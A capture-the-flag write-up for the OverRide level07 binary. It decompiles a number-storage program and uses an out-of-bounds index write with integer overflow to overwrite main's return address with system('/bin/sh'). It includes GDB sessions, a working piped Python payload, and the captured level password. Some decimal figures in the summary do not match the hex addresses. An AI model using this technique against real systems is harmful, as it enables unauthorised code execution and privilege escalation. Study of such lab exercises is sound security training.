# Program behavior

It seems that the program runs some sort of simple storage service. It can write numbers to an index, read numbers from an index, and quit. Those are the three available commands. We can see that some indexes are reserved and cannot be written to, but reading works on all of them.

```bash
level07@OverRide:~$ ./level07 
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command: store
 Number: 12
 Index: 1
 Completed store command successfully
Input command: store 22
 Number: 22
 Index: 3
 *** ERROR! ***
   This index is reserved for wil!
 *** ERROR! ***
Input command: read 
 Index: 1
 Number at data[1] is 12
 Completed read command successfully
Input command: read    
 Index: 3
 Number at data[3] is 0
 Completed read command successfully
Input command: quit

```

# Static analysis 

## Ghidra

``` c
undefined4 main(undefined4 param_1,int *param_2,int *param_3)
{
  char cVar1;
  byte bVar2;
  int iVar3;
  uint uVar4;
  byte *pbVar5;
  undefined4 *puVar6;
  char *pcVar7;
  byte *pbVar8;
  int in_GS_OFFSET;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  byte bVar12;
  int *local_1c8;
  int *local_1c4;
  undefined4 local_1bc [100];
  undefined4 local_2c;
  byte local_28 [20];
  int local_14;
  
  bVar12 = 0;
  local_1c4 = param_2;
  local_1c8 = param_3;
  local_14 = *(int *)(in_GS_OFFSET + 0x14);
  local_2c = 0;
  local_28[0] = 0;
  local_28[1] = 0;
  local_28[2] = 0;
  local_28[3] = 0;
  local_28[4] = 0;
  local_28[5] = 0;
  local_28[6] = 0;
  local_28[7] = 0;
  local_28[8] = 0;
  local_28[9] = 0;
  local_28[10] = 0;
  local_28[0xb] = 0;
  local_28[0xc] = 0;
  local_28[0xd] = 0;
  local_28[0xe] = 0;
  local_28[0xf] = 0;
  local_28[0x10] = 0;
  local_28[0x11] = 0;
  local_28[0x12] = 0;
  local_28[0x13] = 0;
  puVar6 = local_1bc;
  for (iVar3 = 100; iVar3 != 0; iVar3 = iVar3 + -1) {
    *puVar6 = 0;
    puVar6 = puVar6 + 1;
  }
  for (; *local_1c4 != 0; local_1c4 = local_1c4 + 1) {
    uVar4 = 0xffffffff;
    pcVar7 = (char *)*local_1c4;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar7;
      pcVar7 = pcVar7 + (uint)bVar12 * -2 + 1;
    } while (cVar1 != '\0');
    memset((void *)*local_1c4,0,~uVar4 - 1);
  }
  for (; *local_1c8 != 0; local_1c8 = local_1c8 + 1) {
    uVar4 = 0xffffffff;
    pcVar7 = (char *)*local_1c8;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar7;
      pcVar7 = pcVar7 + (uint)bVar12 * -2 + 1;
    } while (cVar1 != '\0');
    memset((void *)*local_1c8,0,~uVar4 - 1);
  }
  puts(
      "----------------------------------------------------\n  Welcome to wil\'s crappy number storage service!   \n----------------------------------------------------\n Commands:                                          \n    store - store a number into the data storage    \n    read  - read a number from the data storage     \n    quit  - exit the program                        \n----------------------------------------------------\n   wil has reserved some storage :>                 \n----------------------------------------------------\n"
      );
  do {
    printf("Input command: ");
    local_2c = 1;
    fgets((char *)local_28,0x14,stdin);
    uVar4 = 0xffffffff;
    pbVar5 = local_28;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      bVar2 = *pbVar5;
      pbVar5 = pbVar5 + (uint)bVar12 * -2 + 1;
    } while (bVar2 != 0);
    uVar4 = ~uVar4;
    bVar9 = uVar4 == 1;
    bVar11 = uVar4 == 2;
    local_28[uVar4 - 2] = 0;
    iVar3 = 5;
    pbVar5 = local_28;
    pbVar8 = (byte *)"store";
    do {
      if (iVar3 == 0) break;
      iVar3 = iVar3 + -1;
      bVar9 = *pbVar5 < *pbVar8;
      bVar11 = *pbVar5 == *pbVar8;
      pbVar5 = pbVar5 + (uint)bVar12 * -2 + 1;
      pbVar8 = pbVar8 + (uint)bVar12 * -2 + 1;
    } while (bVar11);
    bVar10 = false;
    bVar9 = (!bVar9 && !bVar11) == bVar9;
    if (bVar9) {
      local_2c = store_number(local_1bc);
    }
    else {
      iVar3 = 4;
      pbVar5 = local_28;
      pbVar8 = &DAT_08048d61;
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar10 = *pbVar5 < *pbVar8;
        bVar9 = *pbVar5 == *pbVar8;
        pbVar5 = pbVar5 + (uint)bVar12 * -2 + 1;
        pbVar8 = pbVar8 + (uint)bVar12 * -2 + 1;
      } while (bVar9);
      bVar11 = false;
      bVar9 = (!bVar10 && !bVar9) == bVar10;
      if (bVar9) {
        local_2c = read_number(local_1bc);
      }
      else {
        iVar3 = 4;
        pbVar5 = local_28;
        pbVar8 = &DAT_08048d66;
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          bVar11 = *pbVar5 < *pbVar8;
          bVar9 = *pbVar5 == *pbVar8;
          pbVar5 = pbVar5 + (uint)bVar12 * -2 + 1;
          pbVar8 = pbVar8 + (uint)bVar12 * -2 + 1;
        } while (bVar9);
        if ((!bVar11 && !bVar9) == bVar11) {
          if (local_14 != *(int *)(in_GS_OFFSET + 0x14)) {
                    /* WARNING: Subroutine does not return */
            __stack_chk_fail();
          }
          return 0;
        }
      }
    }
    if (local_2c == 0) {
      printf(" Completed %s command successfully\n",(char *)local_28);
    }
    else {
      printf(" Failed to do %s command\n",(char *)local_28);
    }
    local_28[0] = 0;
    local_28[1] = 0;
    local_28[2] = 0;
    local_28[3] = 0;
    local_28[4] = 0;
    local_28[5] = 0;
    local_28[6] = 0;
    local_28[7] = 0;
    local_28[8] = 0;
    local_28[9] = 0;
    local_28[10] = 0;
    local_28[0xb] = 0;
    local_28[0xc] = 0;
    local_28[0xd] = 0;
    local_28[0xe] = 0;
    local_28[0xf] = 0;
    local_28[0x10] = 0;
    local_28[0x11] = 0;
    local_28[0x12] = 0;
    local_28[0x13] = 0;
  } while( true );
}

undefined4 read_number(int param_1)
{
  uint param1;
  
  printf(" Index: ");
  param1 = get_unum();
  printf(" Number at data[%u] is %u\n",param1,*(uint *)(param1 * 4 + param_1));
  return 0;
}

undefined4 store_number(int param_1)
{
  uint uVar1;
  uint uVar2;
  undefined4 uVar3;
  
  printf(" Number: ");
  uVar1 = get_unum();
  printf(" Index: ");
  uVar2 = get_unum();
  if ((uVar2 % 3 == 0) || (uVar1 >> 0x18 == 0xb7)) {
    puts(" *** ERROR! ***");
    puts("   This index is reserved for wil!");
    puts(" *** ERROR! ***");
    uVar3 = 1;
  }
  else {
    *(uint *)(uVar2 * 4 + param_1) = uVar1;
    uVar3 = 0;
  }
  return uVar3;
}
```

## Code Analysis

Let's take a look at the storing function. The following lines are especially interesting:

``` c
if ((uVar2 % 3 == 0) || (uVar1 >> 0x18 == 0xb7)) {
    puts(" *** ERROR! ***");
    puts("   This index is reserved for wil!");
    puts(" *** ERROR! ***");
    uVar3 = 1;
  }
```

Here, `uVar2` is the input `index` and `uVar1` is the input `value`. This tells us that we cannot write to indexes divisible by 3. It also tells us that values cannot start with `0xb7*`. We assume that the value limitation restricts writing certain addresses.

The second interesting line is:

``` c
*(uint *)(uVar2 * 4 + param_1) = uVar1;
```

We can see that `uVar2` is multiplied by 4, which means that the highest two bytes can overflow. We can avoid the `uVar2 % 3 == 0` check by manipulating the highest 2 bits.

Secondly, we can see that `main` calls `return` when the `quit` command is entered. This means we can possibly overwrite the **return address**, since `store` has no real upper limit for the index.

# Design payload

First, we need to find the index to overwrite.

## GDB getting return address

``` bash
level07@OverRide:~$ gdb level07 
```

We set a breakpoint right after the `store` function, which will help us inspect the stack where we wrote our value.

``` bash
b *0x080488ef
```

We run the program and enter a recognizable value at index 1.

``` bash
(gdb) start
Temporary breakpoint 2 at 0x8048729
Starting program: /home/users/level07/level07 

Temporary breakpoint 2, 0x08048729 in main ()
(gdb) c
Continuing.
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command: store
 Number: 128
 Index: 1

Breakpoint 1, 0x080488ef in main ()
```

Then we find the return address. It is the same address as the saved EIP in the frame.

``` bash
(gdb) info frame
Stack level 0, frame at 0xffffd720:
 eip = 0x80488ef in main; saved eip 0xf7e45513
 Arglist at 0xffffd718, args: 
 Locals at 0xffffd718, Previous frame's sp is 0xffffd720
 Saved registers:
  ebx at 0xffffd70c, ebp at 0xffffd718, esi at 0xffffd710, edi at 0xffffd714, eip at 0xffffd71c
```

Our return address is `0xf7e45513`.

Next, we search for our input value (128 or 0x00000080) at index 1. We also know the return address, so we can find the index at which it is stored.

We scan a large chunk of the stack.

``` bash
(gdb)  x/250wx $esp
0xffffd530:	0xffffd554	0x00000014	0xf7fcfac0	0xf7fdc714
0xffffd540:	0x00000098	0xffffffff	0xffffd80c	0xffffd7b8
0xffffd550:	0x00000000	0x00000000	0x00000080	0x00000000  //Third word in this line is index 1 with value 0x80 == 128
0xffffd560:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd570:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd580:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd590:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5a0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5b0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5c0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5d0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5e0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd5f0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd600:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd610:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd620:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd630:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd640:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd650:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd660:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd670:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd680:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd690:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd6a0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd6b0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd6c0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd6d0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd6e0:	0x00000000	0x00000001	0x726f7473	0x00000065
0xffffd6f0:	0x00000000	0x00000000	0x00000000	0x3cfacb00
0xffffd700:	0xf7feb620	0x00000000	0x08048a09	0xf7fceff4
0xffffd710:	0x00000000	0x00000000	0x00000000	0xf7e45513 // Return address from the frame is the last word in this line 
0xffffd720:	0x00000001	0xffffd7b4	0xffffd7bc	0xf7fd3000 // which maps on index 114
0xffffd730:	0x00000000	0xffffd71c	0xffffd7bc	0x00000000
0xffffd740:	0x080482b8	0xf7fceff4	0x00000000	0x00000000
0xffffd750:	0x00000000	0x2836644f	0x1f31805f	0x00000000
0xffffd760:	0x00000000	0x00000000	0x00000001	0x08048510
0xffffd770:	0x00000000	0xf7ff0a50	0xf7e45429	0xf7ffcff4
0xffffd780:	0x00000001	0x08048510	0x00000000	0x08048531
0xffffd790:	0x08048723	0x00000001	0xffffd7b4	0x08048a00
0xffffd7a0:	0x08048a70	0xf7feb620	0xffffd7ac	0xf7ffd918
0xffffd7b0:	0x00000001	0xffffd8d7	0x00000000	0xffffd8f3
0xffffd7c0:	0xffffd903	0xffffd917	0xffffd937	0xffffd94a
0xffffd7d0:	0xffffd957	0xffffde78	0xffffde84	0xffffded1
0xffffd7e0:	0xffffdee8	0xffffdef7	0xffffdf0f	0xffffdf20
0xffffd7f0:	0xffffdf29	0xffffdf42	0xffffdf4a	0xffffdf5c
0xffffd800:	0xffffdf6c	0xffffdf9a	0xffffdfba	0x00000000
0xffffd810:	0x00000020	0xf7fdb430	0x00000021	0xf7fdb000
0xffffd820:	0x00000010	0x178bfbff	0x00000006	0x00001000
0xffffd830:	0x00000011	0x00000064	0x00000003	0x08048034
0xffffd840:	0x00000004	0x00000020	0x00000005	0x00000009
0xffffd850:	0x00000007	0xf7fdc000	0x00000008	0x00000000
0xffffd860:	0x00000009	0x08048510	0x0000000b	0x000003ef
0xffffd870:	0x0000000c	0x000003ef	0x0000000d	0x000003ef
0xffffd880:	0x0000000e	0x000003ef	0x00000017	0x00000000
0xffffd890:	0x00000019	0xffffd8bb	0x0000001f	0xffffdfdc
0xffffd8a0:	0x0000000f	0xffffd8cb	0x00000000	0x00000000
0xffffd8b0:	0x00000000	0x00000000	0x78000000	0x123cfacb
0xffffd8c0:	0xa7d86bcc	0x7c067997	0x698dfde3	0x00363836
0xffffd8d0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd8e0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd8f0:	0x00000000	0x00000000	0x00000000	0x00000000
0xffffd900:	0x00000000	0x00000000
```

The index to overwrite is `114`. Since it is divisible by 3, we need to add `0x40000000` to it, as discussed in the chapter above, which gives us `1073741824`.

Secondly, we need to find the address from which we want to execute code and its possible parameters.

## Locate the Address of `system()`

The address of the `system()` function inside `libc` must be identified.

With `gdb`, we need to run:

```bash
gdb ./level07
```

And inside the debugger:

```bash
 start
 print system
```

Address used:

```text
0xf7e6aed0
```

This function will execute shell commands.

---

## Locate the `"/bin/sh"` String

A valid pointer to the `"/bin/sh"` string must be supplied as the first argument to `system()`.

To find the address of such a string, we will do a blanket search across all included libraries.

To display all included libraries at runtime:

```bash
gdb ./level07
```

And inside the debugger:

```bash
 start
 info proc mappings
```

This returns something similar to:

```bash
process 1644
Mapped address spaces:

	Start Addr   End Addr       Size     Offset objfile
	 0x8048000 0x8049000     0x1000        0x0 /home/users/level07/level07
	 0x8049000 0x804a000     0x1000     0x1000 /home/users/level07/level07
	 0x804a000 0x804b000     0x1000     0x2000 /home/users/level07/level07
	0xf7e2b000 0xf7e2c000     0x1000        0x0 
	0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
	0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
	0xf7fd0000 0xf7fd4000     0x4000        0x0 
	0xf7fd8000 0xf7fdb000     0x3000        0x0 
	0xf7fdb000 0xf7fdc000     0x1000        0x0 [vdso]
	0xf7fdc000 0xf7ffc000    0x20000        0x0 /lib32/ld-2.15.so
	0xf7ffc000 0xf7ffd000     0x1000    0x1f000 /lib32/ld-2.15.so
	0xf7ffd000 0xf7ffe000     0x1000    0x20000 /lib32/ld-2.15.so
	0xfffdd000 0xffffe000    0x21000        0x0 [stack]
```

To scan all libraries globally, start at the lowest library address `(0xb7e2c000)` and define a search range of `2000000 bytes` to ensure full coverage.

```bash
  find 0xf7e2b000, +2000000, "/bin/sh"
```

Address used:

```text
0xf7f897ec
```

## Summary

So, we want to write the `system()` address `4159090384 (0xf7e6aed0)` at index `1073741824 (114 + 0x40000000)`.

For index 115, we don't care about it since that is a space for the return value.

At index 116, we give `system()` its first parameter, which is the `"/bin/sh"` address `4160568180 (0xf7f897ec)`.

So, we assemble the payload:

``` bash
(python -c 'import sys, time
input_store = "store"
input114_1 = "4159090384"
input114_2 = "1073741938"
input116_1 = "4160264172"
input116_2 = "116"
input_quit = "quit"
for v in [input_store, input114_1, input114_2, input_store, input116_1, input116_2, input_quit]:
    sys.stdout.write(v + "\n")
    sys.stdout.flush()
    time.sleep(0.5)'; cat) | ./level07
```

# Exploit

```bash
level07@OverRide:~$ (python -c 'import sys, time
input_store = "store"
input114_1 = "4159090384"
input114_2 = "1073741938"
input116_1 = "4160264172"
input116_2 = "116"
input_quit = "quit"
for v in [input_store, input114_1, input114_2, input_store, input116_1, input116_2, input_quit]:                                                                     
    sys.stdout.write(v + "\n")
    sys.stdout.flush()
    time.sleep(0.5)'; cat) | ./level07
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command:  Number:  Index:  Completed store command successfully
Input command:  Number:  Index:  Completed store command successfully
cat backups/home/users/level07/.pass        
cat: backups/home/users/level07/.pass: Permission denied
cat backups/home/users/level08/.pass
cat: backups/home/users/level08/.pass: Permission denied
cat /home/users/level08/.pass       
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```

# Pass

```
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```